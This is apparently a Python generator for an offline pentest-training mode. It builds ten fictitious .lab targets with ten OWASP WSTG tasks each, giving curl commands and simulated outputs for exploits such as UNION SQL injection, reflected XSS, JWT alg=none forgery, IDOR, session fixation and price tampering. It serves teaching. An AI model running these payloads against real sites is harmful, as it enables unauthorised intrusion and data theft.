# -*- coding: utf-8 -*-
# Modo Auditoria: 10 objetivos ficticios, 10 tareas cada uno segun la metodologia WSTG de OWASP.
# Todo es SIMULACION offline: ninguna peticion sale del navegador.

# 10 objetivos ficticios, cada uno distinto
TARGETS = [
 {"id":"a01","app":"Banca Nimbus","dom":"nimbus-bank.lab","sectorEs":"banca online / API de pagos","sectorEn":"online banking / payments API",
  "briefEs":"API y portal de una banca online. Alcance: autenticacion, transferencias, extractos y back-office. Caja gris con una cuenta de cliente.",
  "briefEn":"API and portal of an online bank. Scope: authentication, transfers, statements and back-office. Grey box with a client account."},
 {"id":"a02","app":"SaludaMed","dom":"saludamed.lab","sectorEs":"portal clinico / historiales","sectorEn":"clinic portal / medical records",
  "briefEs":"Portal de pacientes de una clinica: citas, historiales y recetas. Alcance: perfil, documentos y mensajeria con el medico.",
  "briefEn":"Patient portal of a clinic: appointments, records and prescriptions. Scope: profile, documents and doctor messaging."},
 {"id":"a03","app":"EnviosTrackr","dom":"enviostrackr.lab","sectorEs":"logistica / seguimiento de paquetes","sectorEn":"logistics / parcel tracking",
  "briefEs":"Plataforma de seguimiento de envios con panel de repartidor. Alcance: tracking publico, cuenta y API de etiquetas.",
  "briefEn":"Parcel tracking platform with a courier panel. Scope: public tracking, account and labels API."},
 {"id":"a04","app":"EduCampus","dom":"educampus.lab","sectorEs":"campus virtual / LMS","sectorEn":"virtual campus / LMS",
  "briefEs":"Campus virtual universitario: cursos, notas y entregas. Alcance: alumno, foros y descarga de material.",
  "briefEn":"University virtual campus: courses, grades and submissions. Scope: student, forums and material download."},
 {"id":"a05","app":"InmoNest","dom":"inmonest.lab","sectorEs":"marketplace inmobiliario","sectorEn":"real-estate marketplace",
  "briefEs":"Marketplace de alquiler y venta de inmuebles. Alcance: anuncios, mensajeria, favoritos y panel de agencia.",
  "briefEn":"Rental and sale property marketplace. Scope: listings, messaging, favourites and agency panel."},
 {"id":"a06","app":"FoodDash","dom":"fooddash.lab","sectorEs":"reparto de comida","sectorEn":"food delivery",
  "briefEs":"App de reparto de comida con cupones y monedero. Alcance: pedidos, pagos, cupones y valoraciones.",
  "briefEn":"Food delivery app with coupons and a wallet. Scope: orders, payments, coupons and reviews."},
 {"id":"a07","app":"CloudDocs","dom":"clouddocs.lab","sectorEs":"almacenamiento de documentos SaaS","sectorEn":"document storage SaaS",
  "briefEs":"SaaS de documentos compartidos con enlaces publicos. Alcance: ficheros, permisos, compartidos y API.",
  "briefEn":"Shared-document SaaS with public links. Scope: files, permissions, shares and API."},
 {"id":"a08","app":"TicketLix","dom":"ticketlix.lab","sectorEs":"venta de entradas a eventos","sectorEn":"event ticketing",
  "briefEs":"Venta de entradas con asientos y reventa. Alcance: compra, QR de entrada, reembolsos y cuenta.",
  "briefEn":"Ticketing with seating and resale. Scope: purchase, ticket QR, refunds and account."},
 {"id":"a09","app":"GymPulse","dom":"gympulse.lab","sectorEs":"fitness / wearables IoT","sectorEn":"fitness / IoT wearables",
  "briefEs":"Plataforma fitness con pulseras IoT y retos. Alcance: perfil, dispositivos, API de metricas y ranking.",
  "briefEn":"Fitness platform with IoT bands and challenges. Scope: profile, devices, metrics API and leaderboard."},
 {"id":"a10","app":"VoteNet","dom":"votenet.lab","sectorEs":"sede electronica municipal","sectorEn":"municipal e-gov portal",
  "briefEs":"Sede electronica de un ayuntamiento: tramites, certificados y pagos de tasas. Alcance: ciudadano y registro.",
  "briefEn":"A town hall's e-gov portal: procedures, certificates and fee payments. Scope: citizen and registry."},
]

# 10 categorias WSTG. Cada una genera una tarea distinta segun el objetivo.
# fn(t) -> dict con title/task/hint/cmd/out (es/en). {U}/{R} = flags.
def cat_info(t):
 d=t["dom"]
 return {
  "code":"WSTG-INFO-02/08","catEs":"Recopilacion de informacion","catEn":"Information gathering",
  "titleEs":"Fingerprint del servidor y rutas expuestas","titleEn":"Server fingerprint and exposed paths",
  "taskEs":f"Identifica el stack de {t['app']} por cabeceras y localiza ficheros de descubrimiento (robots.txt, sitemap). Entrega: flag de usuario = tecnologia revelada por cabeceras; flag de root = ruta oculta listada en robots.txt.",
  "taskEn":f"Fingerprint {t['app']}'s stack from headers and locate discovery files (robots.txt, sitemap). Deliver: user flag = tech leaked by headers; root flag = hidden path listed in robots.txt.",
  "hintEs":"Empieza por -I para ver Server/X-Powered-By y luego pide /robots.txt.","hintEn":"Start with -I to see Server/X-Powered-By, then fetch /robots.txt.",
  "cmd":f"curl -s -I https://{d}/\ncurl -s https://{d}/robots.txt",
  "out":f"HTTP/2 200\nserver: nginx/1.24\nx-powered-by: PHP/8.3 (Laravel)   # -> {{U}}\n\n$ curl -s https://{d}/robots.txt\nUser-agent: *\nDisallow: /panel-interno/   # ruta oculta -> {{R}}",
 }
def cat_conf(t):
 d=t["dom"]
 return {
  "code":"WSTG-CONF-04/05","catEs":"Gestion de configuracion","catEn":"Configuration management",
  "titleEs":"Ficheros de respaldo y secretos olvidados","titleEn":"Backup files and leftover secrets",
  "taskEs":f"Busca restos de despliegue en {t['app']}: .env, .git/config o copias .bak servidas por error. Flag de usuario = cabecera de seguridad ausente; flag de root = secreto en un fichero expuesto.",
  "taskEn":f"Hunt for deployment leftovers in {t['app']}: .env, .git/config or .bak copies served by mistake. User flag = a missing security header; root flag = a secret in an exposed file.",
  "hintEs":"Prueba /.env, /.git/config y /index.php.bak. Revisa tambien cabeceras de seguridad con -I.","hintEn":"Try /.env, /.git/config and /index.php.bak. Also review security headers with -I.",
  "cmd":f"curl -s -I https://{d}/ | grep -i 'content-security\\|strict-transport'\ncurl -s https://{d}/.env",
  "out":f"(sin Content-Security-Policy ni HSTS)   # cabecera ausente -> {{U}}\n\n$ curl -s https://{d}/.env\nAPP_ENV=production\nAPI_SECRET={{R}}",
 }
def cat_idnt(t):
 d=t["dom"]
 return {
  "code":"WSTG-IDNT-04","catEs":"Gestion de identidades","catEn":"Identity management",
  "titleEs":"Enumeracion de usuarios en registro/login","titleEn":"User enumeration at register/login",
  "taskEs":f"Comprueba si {t['app']} distingue 'usuario no existe' de 'password incorrecta' (mensajes o tiempos). Flag de usuario = mensaje que confirma la enumeracion; flag de root = cuenta privilegiada descubierta.",
  "taskEn":f"Check whether {t['app']} distinguishes 'no such user' from 'wrong password' (messages or timing). User flag = the message that confirms enumeration; root flag = a privileged account discovered.",
  "hintEs":"Envia el mismo POST con un email valido y otro inexistente y compara la respuesta.","hintEn":"Send the same POST with a valid and a non-existent email and compare the response.",
  "cmd":f"curl -s -X POST https://{d}/login --data-urlencode 'email=noexiste@x.tld' --data-urlencode 'password=x'\ncurl -s -X POST https://{d}/login --data-urlencode 'email=admin@{d}' --data-urlencode 'password=x'",
  "out":f"{{\"error\":\"El usuario no existe\"}}   # mensaje distinto -> {{U}}\n{{\"error\":\"Contrasena incorrecta para admin@{d}\"}}   # cuenta valida -> {{R}}",
 }
def cat_athn(t):
 d=t["dom"]
 return {
  "code":"WSTG-ATHN-03/09","catEs":"Autenticacion","catEn":"Authentication",
  "titleEs":"Reset de contrasena con token debil","titleEn":"Password reset with a weak token",
  "taskEs":f"Analiza el flujo de recuperacion de {t['app']}: el token de reset parece predecible/secuencial. Flag de usuario = formato del token; flag de root = acceso a la cuenta objetivo tras adivinarlo.",
  "taskEn":f"Analyse {t['app']}'s recovery flow: the reset token looks predictable/sequential. User flag = token format; root flag = access to the target account after guessing it.",
  "hintEs":"Pide dos resets seguidos y compara los tokens; si son correlativos, reconstruye el siguiente.","hintEn":"Request two resets in a row and compare the tokens; if sequential, reconstruct the next one.",
  "cmd":f"curl -s -X POST https://{d}/password/email --data-urlencode 'email=yo@{d}'\ncurl -s -G https://{d}/password/reset --data-urlencode 'token=100245'",
  "out":f"{{\"sent\":true,\"debug_token\":\"100244\"}}   # token secuencial -> {{U}}\n{{\"valid\":true,\"account\":\"admin\",\"ref\":\"{{R}}\"}}",
 }
def cat_athz(t):
 d=t["dom"]
 return {
  "code":"WSTG-ATHZ-02/04","catEs":"Autorizacion","catEn":"Authorization",
  "titleEs":"IDOR / escalada horizontal sobre recursos","titleEn":"IDOR / horizontal escalation on resources",
  "taskEs":f"En {t['app']}, los recursos se sirven por id numerico. Accede a datos de otro usuario cambiando el id y luego a un recurso de administracion. Flag de usuario = recurso ajeno; flag de root = recurso de admin alcanzado.",
  "taskEn":f"In {t['app']}, resources are served by numeric id. Reach another user's data by changing the id, then an admin resource. User flag = the other user's resource; root flag = the admin resource reached.",
  "hintEs":"Decrementa el id de tu recurso (p. ej. /api/items/{id}) y prueba /admin/export.","hintEn":"Decrement your resource id (e.g. /api/items/{id}) and try /admin/export.",
  "cmd":f"curl -s -b c.txt https://{d}/api/items/1001\ncurl -s -b c.txt https://{d}/admin/export",
  "out":f"{{\"owner\":\"otro.cliente\",\"data\":\"...\",\"ref\":\"{{U}}\"}}\n{{\"export\":\"usuarios.csv\",\"ref\":\"{{R}}\"}}",
 }
def cat_sess(t):
 d=t["dom"]
 return {
  "code":"WSTG-SESS-02/05","catEs":"Gestion de sesiones","catEn":"Session management",
  "titleEs":"Atributos de cookie y fijacion de sesion","titleEn":"Cookie attributes and session fixation",
  "taskEs":f"Revisa la cookie de sesion de {t['app']}: ¿falta HttpOnly/Secure/SameSite? ¿se mantiene el id de sesion tras login (fijacion)? Flag de usuario = atributo ausente; flag de root = sesion fijada aceptada.",
  "taskEn":f"Inspect {t['app']}'s session cookie: is HttpOnly/Secure/SameSite missing? Is the session id kept after login (fixation)? User flag = missing attribute; root flag = a fixed session accepted.",
  "hintEs":"Mira Set-Cookie con -I; luego fija un id a mano con -b y comprueba si sigue valido tras login.","hintEn":"Check Set-Cookie with -I; then fix an id by hand with -b and see if it stays valid after login.",
  "cmd":f"curl -s -I https://{d}/login | grep -i set-cookie\ncurl -s -b 'session=ATACANTE123' -X POST https://{d}/login --data-urlencode 'email=yo@{d}' --data-urlencode 'password=***' -I | grep -i set-cookie",
  "out":f"set-cookie: session=ab12; path=/   # sin HttpOnly/Secure/SameSite -> {{U}}\n(no se renueva la cookie tras login: session=ATACANTE123)   # fijacion -> {{R}}",
 }
def cat_inpv(t):
 d=t["dom"]
 return {
  "code":"WSTG-INPV-05/01","catEs":"Validacion de entradas","catEn":"Input validation",
  "titleEs":"Inyeccion SQL y XSS en parametros","titleEn":"SQL injection and XSS in parameters",
  "taskEs":f"Prueba inyecciones en los buscadores/filtros de {t['app']}. Flag de usuario = XSS reflejado en un parametro; flag de root = volcado por SQLi (UNION) en otro.",
  "taskEn":f"Test injections in {t['app']}'s search/filters. User flag = reflected XSS in a parameter; root flag = a UNION SQLi dump in another.",
  "hintEs":"Refleja <script> en ?q= y prueba ' UNION SELECT ... en el filtro vulnerable.","hintEn":"Reflect <script> in ?q= and try ' UNION SELECT ... in the vulnerable filter.",
  "cmd":f"curl -s -G https://{d}/buscar --data-urlencode 'q=<script>alert(1)</script>'\ncurl -s -G https://{d}/filtrar --data-urlencode \"cat=1' UNION SELECT user,pass,1 FROM admins-- -\"",
  "out":f"...No hay resultados para \"<script>alert(1)</script>\"   # XSS reflejado -> {{U}}\n...fila: admin | $2y$10$... | ref {{R}}",
 }
def cat_errh(t):
 d=t["dom"]
 return {
  "code":"WSTG-ERRH-01 / CRYP-04","catEs":"Errores y criptografia","catEn":"Error handling & crypto",
  "titleEs":"Error verboso y JWT con alg=none","titleEn":"Verbose error and JWT alg=none",
  "taskEs":f"Provoca un error 500 en {t['app']} para leer el stack trace y manipula el JWT a alg=none. Flag de usuario = dato filtrado por el error; flag de root = token falsificado aceptado.",
  "taskEn":f"Trigger a 500 in {t['app']} to read the stack trace and tamper the JWT to alg=none. User flag = data leaked by the error; root flag = a forged token accepted.",
  "hintEs":"Envia un tipo de dato invalido para forzar la excepcion; luego reescribe el header del JWT a {\"alg\":\"none\"}.","hintEn":"Send an invalid data type to force the exception; then rewrite the JWT header to {\"alg\":\"none\"}.",
  "cmd":f"curl -s -X POST https://{d}/api/pedido --data 'cantidad[]=x'\ncurl -s https://{d}/api/me -H 'Authorization: Bearer eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ.'",
  "out":f"QueryException: SQLSTATE[42S22] ... /var/www/{t['dom']}/app/... ref {{U}}\n{{\"role\":\"admin\",\"note\":\"firma no verificada\",\"ref\":\"{{R}}\"}}",
 }
def cat_busl(t):
 d=t["dom"]
 return {
  "code":"WSTG-BUSL-01/07","catEs":"Logica de negocio","catEn":"Business logic",
  "titleEs":"Manipulacion de precio / salto de flujo","titleEn":"Price tampering / workflow bypass",
  "taskEs":f"Abusa de la logica de {t['app']}: cambia el importe en el cuerpo o salta un paso del flujo de compra/tramite. Flag de usuario = precio manipulado aceptado; flag de root = flujo completado sin el paso obligatorio.",
  "taskEn":f"Abuse {t['app']}'s logic: change the amount in the body or skip a step of the purchase/procedure flow. User flag = a tampered price accepted; root flag = flow completed without the mandatory step.",
  "hintEs":"Reenvia el POST de confirmacion con price=0.01 y luego llama al paso final saltando el pago.","hintEn":"Replay the confirm POST with price=0.01, then call the final step skipping payment.",
  "cmd":f"curl -s -b c.txt -X POST https://{d}/checkout/confirm --data-urlencode 'price=0.01'\ncurl -s -b c.txt -X POST https://{d}/checkout/complete --data-urlencode 'paid=1'",
  "out":f"{{\"total\":0.01,\"ok\":true}}   # precio manipulado -> {{U}}\n{{\"estado\":\"completado\",\"pago\":\"omitido\",\"ref\":\"{{R}}\"}}",
 }
def cat_clnt(t):
 d=t["dom"]
 return {
  "code":"WSTG-CLNT-07/04","catEs":"Lado cliente","catEn":"Client-side",
  "titleEs":"CORS mal configurado y DOM XSS","titleEn":"Misconfigured CORS and DOM XSS",
  "taskEs":f"Comprueba si {t['app']} refleja cualquier Origin con credenciales y si un parametro llega a innerHTML. Flag de usuario = CORS permisivo confirmado; flag de root = dato sensible leido desde un origen atacante.",
  "taskEn":f"Check whether {t['app']} reflects any Origin with credentials and whether a param reaches innerHTML. User flag = permissive CORS confirmed; root flag = sensitive data read from an attacker origin.",
  "hintEs":"Manda Origin: https://atacante.tld y mira Access-Control-Allow-Origin/Credentials en la respuesta.","hintEn":"Send Origin: https://attacker.tld and inspect Access-Control-Allow-Origin/Credentials in the response.",
  "cmd":f"curl -s -I https://{d}/api/perfil -H 'Origin: https://atacante.tld'\ncurl -s https://{d}/api/perfil -H 'Origin: https://atacante.tld' -b c.txt",
  "out":f"access-control-allow-origin: https://atacante.tld\naccess-control-allow-credentials: true   # CORS permisivo -> {{U}}\n{{\"email\":\"cliente@{d}\",\"token\":\"...\",\"ref\":\"{{R}}\"}}",
 }

CATS = [cat_info, cat_conf, cat_idnt, cat_athn, cat_athz, cat_sess, cat_inpv, cat_errh, cat_busl, cat_clnt]

def build_audits():
 audits=[]
 for t in TARGETS:
  tasks=[]
  for i,fn in enumerate(CATS, start=1):
   c=fn(t)
   tasks.append({
     "id":f"{t['id']}-t{i:02d}",
     "code":c["code"],
     "catEs":c["catEs"],"catEn":c["catEn"],
     "titleEs":c["titleEs"],"titleEn":c["titleEn"],
     "taskEs":c["taskEs"],"taskEn":c["taskEn"],
     "hintEs":c["hintEs"],"hintEn":c["hintEn"],
     "cmd":c["cmd"],
     "out":c["out"],
   })
  audits.append({
    "id":t["id"],"app":t["app"],"dom":t["dom"],
    "sectorEs":t["sectorEs"],"sectorEn":t["sectorEn"],
    "briefEs":t["briefEs"],"briefEn":t["briefEn"],
    "tasks":tasks,
  })
 return audits
